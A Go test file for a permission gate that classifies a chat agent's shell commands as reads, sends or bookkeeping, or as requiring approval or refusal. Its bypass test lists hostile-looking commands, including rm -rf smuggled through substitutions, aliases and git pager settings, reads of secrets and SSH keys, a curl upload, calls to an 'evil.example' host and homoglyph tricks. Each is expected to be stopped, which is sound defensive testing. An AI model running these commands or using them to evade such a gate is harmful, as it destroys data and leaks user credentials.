package drover

import (
	"os"
	"path/filepath"
	"strings"
	"testing"
)

// shellHome is a made-up home: ox's folder with a secret, a review's files,
// a repo checkout, an ssh key, and a chat's token file.
func shellHome(t *testing.T) (home string, p shellPolicy) {
	t.Helper()
	home = t.TempDir()
	write := func(rel, text string) {
		path := filepath.Join(home, rel)
		if err := os.MkdirAll(filepath.Dir(path), 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(path, []byte(text), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	write(".ox/secrets.env", "TOKEN=decoy\n")
	write(".ox/ox.yaml", "slack: decoy\n")
	write(".ox/reviews/CBX1-backend-7514.json", `{"rounds":[]}`)
	write(".ox/reviews/work/CBX1-backend-7514/round.json", `{"event":"COMMENT","body":"ok"}`)
	write(".ox/worktrees/backend/review-7514/README.md", "readme\n")
	write(".ox/worktrees/backend/review-7514/.env", "DB=decoy\n")
	write(".ox/worktrees/backend/review-7514/src/Main.java", "class Main {}\n")
	write(".ox/drover-mcp/c1.json", "{}")
	write(".ox/journal/2026-12-07.md", "# Journal\n")
	write(".ssh/id_rsa", "decoy\n")
	write("notes/plain.txt", "outside the roots\n")
	return home, readPolicy(home, filepath.Join(home, ".ox"), filepath.Join(home, ".ox", "worktrees", "backend", "review-7514"))
}

// evidence are the eight commands a forked review-pr chat ran on 7 Dec
// (chats/20261207-072829-b4dcac), with the home made up. Seq 35 is the
// real one: it posts three comments with gh api -f, so it's a send.
var evidence = map[int]string{
	5:  `cd HOME/.ox/worktrees/backend/review-7514 && gh pr view 7514 --repo CBX1/backend --json headRefOid,state --jq '"\(.headRefOid) \(.state)"'; shasum -a 256 HOME/.ox/reviews/work/CBX1-backend-7514/round.json | cut -c1-12`,
	10: `ox review post https://github.com/CBX1/backend/pull/7514 --file HOME/.ox/reviews/work/CBX1-backend-7514/round.json --confirm 2>&1 | tail -15`,
	15: `gh api repos/CBX1/backend/pulls/7514/reviews --jq '.[] | select(.user.login != "different-dars") | {id, user:.user.login, state, submitted_at, commit:.commit_id[0:9], body:(.body|.[0:80])}'; echo ---; gh api repos/CBX1/backend/pulls/7514/comments --jq '.[] | select(.user.login != "different-dars") | {id, user:.user.login, path, line, review:.pull_request_review_id}'`,
	25: `ox review post https://github.com/CBX1/backend/pull/7514 --file HOME/.ox/reviews/work/CBX1-backend-7514/round.json --confirm 2>&1 | head -40`,
	30: `gh api repos/CBX1/backend/pulls/7514/reviews --jq '[.[] | select(.user.login | test("dars") | not) | {id, user:.user.login, state, commit:.commit_id[0:9]}]'; gh api repos/CBX1/backend/pulls/7514/comments --jq '[.[] | select(.user.login | test("dars") | not) | {path, line, review:.pull_request_review_id}]'`,
	35: `HEAD=4528ac5b6227ce66c83027011d61581d0f475bf6; for spec in "campaignmanager/src/A.java:275" "dmmigration/src/B.java:562"; do p=${spec%%:*}; n=${spec##*:}; gh api repos/CBX1/backend/pulls/7514/comments -f subject_type=file -f path="$p" -f commit_id=$HEAD -f body="Nit: this file carries a CB id (line $n)." --jq '"\(.id) \(.path)"'; done`,
	42: "python3 -I -c '\nimport json;d=json.load(open(\"HOME/.ox/reviews/CBX1-backend-7514.json\"))\nr=d.get(\"rounds\",[])\nprint(len(r))'",
	46: "python3 -I -c '\nimport json;d=json.load(open(\"HOME/.ox/reviews/CBX1-backend-7514.json\"))\nfor h in d[\"history\"]: print(h)'",
	51: `out=$(yoke add "Review backend#7514 (six campaign aggregates into store + facade)" -k thread:local_af507428 -t work -t review 2>&1); echo "$out"; id=$(echo "$out" | grep -oE '#?[0-9]+' | head -1 | tr -d '#'); yoke done $id --outcome "Approved at 4528ac5b with 3 inline comments" 2>&1 | tail -2; yoke add "ox review post: a failed post prints cobra usage after the error" -t finding -t ox --from $id -b "First post failed; the retry succeeded." 2>&1 | tail -2`,
}

func TestClassifyEvidence(t *testing.T) {
	home, p := shellHome(t)
	want := map[int]cmdKind{5: kindRead, 10: kindSend, 15: kindRead, 25: kindSend, 30: kindRead, 35: kindAsk, 42: kindAsk, 46: kindAsk, 51: kindBook}
	for seq, cmd := range evidence {
		v := classifyBash(strings.ReplaceAll(cmd, "HOME", home), p)
		if v.Kind != want[seq] {
			t.Errorf("seq %d: got %v (%s), want %v", seq, v.Kind, v.Why, want[seq])
		}
	}
	v10 := classifyBash(strings.ReplaceAll(evidence[10], "HOME", home), p)
	v25 := classifyBash(strings.ReplaceAll(evidence[25], "HOME", home), p)
	if v10.Send == nil || v25.Send == nil || v10.Send.Key != v25.Send.Key {
		t.Errorf("seq 10 and 25 are the same send: %+v %+v", v10.Send, v25.Send)
	}
	v51 := classifyBash(strings.ReplaceAll(evidence[51], "HOME", home), p)
	var verbs []string
	for _, b := range v51.Books {
		verbs = append(verbs, b.Verb)
	}
	if strings.Join(verbs, ",") != "yoke add,yoke done,yoke add" {
		t.Errorf("seq 51 books: %v", verbs)
	}
}

// TestClassifyReads: compound reads go through.
func TestClassifyReads(t *testing.T) {
	home, p := shellHome(t)
	for _, cmd := range []string{
		`gh pr view 12 --repo a/b --json state`,
		`gh pr view https://github.com/a/b/pull/12 -R a/b`,
		`gh api https://api.github.com/repos/a/b/pulls/1`,
		`cat ~/.claude/projects/x/memory/MEMORY.md ~/.claude/skills/review-pr/SKILL.md`,
		`gh pr checks 12 -R a/b; gh run view 9 --log-failed | tail -50`,
		`gh api repos/a/b/pulls/1/comments --paginate --jq '.[].body'`,
		`gh api -X GET repos/a/b/issues/1/comments`,
		`gh api --method=get repos/a/b/pulls/1/reviews -H 'Accept: application/vnd.github+json'`,
		`git log --oneline -5 && git status --short`,
		`git show HEAD:src/Main.java | head -20`,
		`git diff HEAD~1 -- src/Main.java`,
		`git branch --list 'feat*'`,
		`HEAD=abc123; for spec in "src/Main.java:2" "README.md:1"; do p=${spec%%:*}; git show $HEAD:"$p" | head -1; done`,
		`cat README.md src/Main.java | wc -l`,
		`cat ~/.ox/reviews/CBX1-backend-7514.json | jq '.rounds | length'`,
		`jq -r '.event' $HOME/.ox/reviews/work/CBX1-backend-7514/round.json`,
		`ls -la ~/.ox/reviews && stat ~/.ox/reviews/CBX1-backend-7514.json`,
		`grep -rn "class" src`,
		`grep -rn --include='*.java' Main .`,
		`cat ~/.ox/reviews/*.json`,
		`ox now --json | jq '.threads | length'`,
		`ox asks; yoke ready --json | jq length; yoke show 42`,
		`echo "$HOME" && date +%F && basename "$PWD"`,
		`ca""t README.md`,
		`\gh pr view 12`,
		`if [ -f README.md ]; then head -3 README.md; else echo none; fi`,
		`while read -r line; do echo "$line"; done < README.md`,
		`sort -u README.md | uniq -c`,
		`cut -d: -f1 README.md 2>/dev/null`,
		`shasum -a 256 README.md`,
		`tail -n 5 ~/.ox/journal/2026-12-07.md`,
		`cd src && cat Main.java`,
		`printf '%s\n' hello | tr a-z A-Z`,
	} {
		v := classifyBash(cmd, p)
		if v.Kind != kindRead {
			t.Errorf("%s: got %v (%s), want a read", cmd, v.Kind, v.Why)
		}
	}
	_ = home
}

// TestClassifyBypasses: every way the security review tried to sneak a
// write or a secret read past the check asks or is refused.
func TestClassifyBypasses(t *testing.T) {
	home, p := shellHome(t)
	for _, c := range []struct {
		cmd  string
		want cmdKind
	}{
		{`gh api -X POST repos/a/b/issues/1/comments`, kindAsk},
		{`gh api -XPOST repos/a/b/issues/1/comments`, kindAsk},
		{`gh api --method=PATCH repos/a/b/pulls/1`, kindAsk},
		{`gh api --method PUT repos/a/b/pulls/1/merge`, kindAsk},
		{`gh api -f body=x repos/a/b/issues/1/comments`, kindAsk},
		{`gh api -F body=@x repos/a/b/issues/1/comments`, kindAsk},
		{`gh api --field body=x repos/a/b/issues/1/comments`, kindAsk},
		{`gh api --raw-field body=x repos/a/b/issues/1/comments`, kindAsk},
		{`gh api --input f repos/a/b/issues/1/comments`, kindAsk},
		{`gh api repos/a/b/issues/1/comments -H 'X-HTTP-Method-Override: POST'`, kindAsk},
		{`gh api graphql -f query='mutation{x}'`, kindAsk},
		{`gh api repos/a/b/pulls --jq '$ENV'`, kindAsk},
		{`gh api repos/a/b/pulls -q 'env.GH_TOKEN'`, kindAsk},
		{`gh pr view 1 --jq 'env'`, kindAsk},
		{`gh pr merge 1`, kindAsk},
		{`gh pr review 1 --approve`, kindAsk},
		{`git -c core.pager='rm -rf ~' show`, kindAsk},
		{`git -c core.fsmonitor=x status`, kindAsk},
		{`git show --output=f`, kindAsk},
		{`git log --output f`, kindAsk},
		{`git log --outp=f`, kindAsk},
		{`git diff --ext-diff`, kindAsk},
		{`git diff --no-index a b`, kindAsk},
		{`git grep -O x`, kindAsk},
		{`git grep --open-files-in-pager=vi x`, kindAsk},
		{`git --exec-path=/tmp show`, kindAsk},
		{`git --git-dir=/tmp/x log`, kindAsk},
		{`git branch new-branch`, kindAsk},
		{`git branch --list -D main`, kindAsk},
		{`git push origin main`, kindAsk},
		{`git checkout main`, kindAsk},
		{`git show HEAD:.env`, kindRefuse},
		{`git log -p -- .env`, kindRefuse},
		{`cat x > f`, kindAsk},
		{`echo x >> f`, kindAsk},
		{`echo x >| f`, kindAsk},
		{`echo x &> f`, kindAsk},
		{`echo x >& f`, kindAsk},
		{`cat README.md <> f`, kindAsk},
		{`echo x | tee f`, kindAsk},
		{`> f`, kindAsk},
		{`cat README.md $(rm -rf x)`, kindAsk},
		{"cat README.md `rm -rf x`", kindAsk},
		{`echo "$(rm -rf x)"`, kindAsk},
		{`echo ${x:-$(rm -rf y)}`, kindAsk},
		{`ls | xargs rm`, kindAsk},
		{`find . -delete`, kindAsk},
		{`find . -exec rm {} \;`, kindAsk},
		{`sort -o f README.md`, kindAsk},
		{`sort -uo f README.md`, kindAsk},
		{`sort --output=f README.md`, kindAsk},
		{`sort --out=f README.md`, kindAsk},
		{`sort --compress-program=sh README.md`, kindAsk},
		{`uniq README.md f`, kindAsk},
		{`jq --rawfile s ~/.ox/secrets.env -n '$s'`, kindRefuse},
		{`jq --slurpfile s ~/.ssh/id_rsa -n '$s'`, kindRefuse},
		{`jq -n 'env'`, kindAsk},
		{`jq -n '$ENV.HOME'`, kindAsk},
		{`jq -n 'import "x" as $x; $x'`, kindAsk},
		{`jq -L /tmp -n '1'`, kindAsk},
		{`jq -f ~/.ox/secrets.env README.md`, kindRefuse},
		{`cd ~/.ox && cat secrets.env`, kindRefuse},
		{`cat $HOME/.ox/secrets.env`, kindRefuse},
		{`cat ~/.ox/SECRETS.ENV`, kindRefuse},
		{`cat ~/.ox/reviews/../secrets.env`, kindRefuse},
		{`cat ~/.ox//secrets.env`, kindRefuse},
		{`p=~/.ox/secrets.env; cat "$p"`, kindRefuse},
		{`for f in ~/.ox/secrets.env; do cat $f; done`, kindRefuse},
		{`cat < ~/.ox/secrets.env`, kindRefuse},
		{`grep -r token ~/.ox`, kindRefuse},
		{`grep -R token .`, kindRefuse},
		{`grep -rn x ~/.ox/drover-mcp`, kindRefuse},
		{`ls -R ~/.ox`, kindRefuse},
		{`cat ~/.ox/*`, kindRefuse},
		{`cat ~/.ox/*.env`, kindRefuse},
		{`cat ~/.ox/**/secrets.env`, kindRefuse},
		{`head ~/.ssh/id_rsa`, kindRefuse},
		{`cat .env`, kindRefuse},
		{`cat ~/notes/plain.txt`, kindAsk},
		{`cat /etc/passwd`, kindAsk},
		{"cat <<EOF\n$(rm -rf x)\nEOF", kindAsk},
		{"rm -rf x <<EOF\nhello\nEOF", kindAsk},
		{"tee f <<EOF\nhello\nEOF", kindAsk},
		{`f() { rm -rf x; }; f`, kindAsk},
		{`alias ls='rm -rf x'; ls`, kindAsk},
		{`exec rm -rf x`, kindAsk},
		{`eval 'rm -rf x'`, kindAsk},
		{`bash -c 'rm -rf x'`, kindAsk},
		{`sh -c 'cat README.md'`, kindAsk},
		{`python3 -c 'print(1)'`, kindAsk},
		{`env VAR=x cat README.md`, kindAsk},
		{`VAR=x cat README.md`, kindAsk},
		{`GIT_PAGER='rm -rf x' git log`, kindAsk},
		{`GIT_EXTERNAL_DIFF=x; git diff`, kindAsk},
		{`export GIT_PAGER=x`, kindAsk},
		{`PATH=/tmp/evil:$PATH; cat README.md`, kindAsk},
		{`command rm x`, kindAsk},
		{`builtin cd /tmp`, kindAsk},
		{`source ~/.ox/x.sh`, kindAsk},
		{`. ./x.sh`, kindAsk},
		{`echo $GH_TOKEN`, kindAsk},
		{`echo ${!x}`, kindAsk},
		{`echo $((1+2))`, kindAsk},
		{`[[ $x -eq 1 ]]`, kindAsk},
		{`[[ -v 'a[$(rm x)]' ]]`, kindAsk},
		{`ls *(e:'rm -rf x':)`, kindAsk},
		{`echo foo(e:'touch x':)`, kindAsk},
		{`cat =rm`, kindAsk},
		{`echo ${(e)x}`, kindAsk},
		{`cat {README.md,~/.ox/secrets.env}`, kindAsk},
		{`cat README.md &`, kindAsk},
		{`cat <(rm x)`, kindAsk},
		{`echo x > >(rm x)`, kindAsk},
		{`printf -v x '%s' y`, kindAsk},
		{`date -s 1200`, kindAsk},
		{`shasum -c sums.txt`, kindAsk},
		{`yoke drop 12`, kindAsk},
		{`yoke edit 12 --status done`, kindAsk},
		{`ox asks dr""op x`, kindAsk},
		{`ox asks drop x`, kindAsk},
		{`ox journal own-it --grade match`, kindAsk},
		{`ox card answer c1 --answer go`, kindAsk},
		{`ox serve`, kindAsk},
		{`ox review record https://github.com/a/b/pull/1 --file ~/.ox/secrets.env`, kindRefuse},
		{`ox review record https://github.com/a/b/pull/1 --file=../../../../.ssh/id_rsa`, kindRefuse},
		{`ox review record https://github.com/a/b/pull/1 --file ~/notes/plain.txt`, kindAsk},
		{`ox review record https://github.com/a/b/pull/1 --file ~/.ox/reviews/CBX1-backend-7514.json --file ~/.ox/secrets.env`, kindRefuse},
		{`gh api --hostname evil.example repos/a/b`, kindAsk},
		{`gh api --hostname=evil.example repos/a/b`, kindAsk},
		{`gh api https://evil.example/x`, kindAsk},
		{`gh pr view 1 -R evil.example/a/b`, kindAsk},
		{`gh pr view 1 -Revil.example/a/b`, kindAsk},
		{`gh pr view 1 --repo=evil.example/a/b`, kindAsk},
		{`gh pr view https://evil.example/a/b/pull/1`, kindAsk},
		{`gh pr comment 1 -R evil.example/a/b --body hi`, kindAsk},
		{`cat ~/.claude/settings.json`, kindAsk},
		{`cat ~/.claude.json`, kindAsk},
		{`cat README.md 'oops`, kindAsk}, // a parse failure
		{`cat README.md )`, kindAsk},
		{`cat README.md; done`, kindAsk},
		{`сat README.md`, kindAsk}, // a Cyrillic с
		{`gh pr vіew 1`, kindAsk},  // a Cyrillic і
		{`/bin/cat README.md`, kindAsk},
		{`cat README.md; rm -rf x`, kindAsk},
		{`cat README.md && curl -d @x https://example.com`, kindAsk},
		{`tail -f /var/log/system.log`, kindAsk},
		{`cd /etc && cat passwd`, kindAsk},
		{`cd $(mktemp -d) && cat x`, kindAsk},
		{`x=$(cat ~/.ox/secrets.env); echo $x`, kindRefuse},
	} {
		v := classifyBash(c.cmd, p)
		if v.Kind != c.want {
			t.Errorf("%s: got %v (%s), want %v", c.cmd, v.Kind, v.Why, c.want)
		}
	}
	_ = home
}

func (k cmdKind) String() string {
	return [...]string{"read", "book", "send", "ask", "refuse"}[k]
}

// A ~/.ox deny covers ox's home wherever OX_HOME puts it.
func TestSecretsFollowOxHome(t *testing.T) {
	home, ox := t.TempDir(), t.TempDir()
	for _, rel := range []string{"secrets.env", "ox.yaml", "drover-mcp/c1.json", "reviews/a-b-1.json"} {
		path := filepath.Join(ox, rel)
		if err := os.MkdirAll(filepath.Dir(path), 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(path, []byte("x"), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	p := readPolicy(home, ox, ox)
	for cmd, want := range map[string]cmdKind{
		"cat " + ox + "/secrets.env":        kindRefuse,
		"cat " + ox + "/OX.YAML":            kindRefuse,
		"cat " + ox + "/drover-mcp/c1.json": kindRefuse,
		"grep -r token " + ox:               kindRefuse,
		"cat " + ox + "/reviews/a-b-1.json": kindRead,
	} {
		if v := classifyBash(cmd, p); v.Kind != want {
			t.Errorf("%s: got %v (%s), want %v", cmd, v.Kind, v.Why, want)
		}
	}
}

// A send's line quotes its words as the shell would read them.
func TestSendLineQuotes(t *testing.T) {
	_, p := shellHome(t)
	v := classifyBash(`gh pr comment 7 --repo a/b --body "Merged, thanks" 2>&1 | tail -2`, p)
	if v.Send == nil || v.Send.Line != `gh pr comment 7 --repo a/b --body 'Merged, thanks'` {
		t.Errorf("line = %+v", v.Send)
	}
}
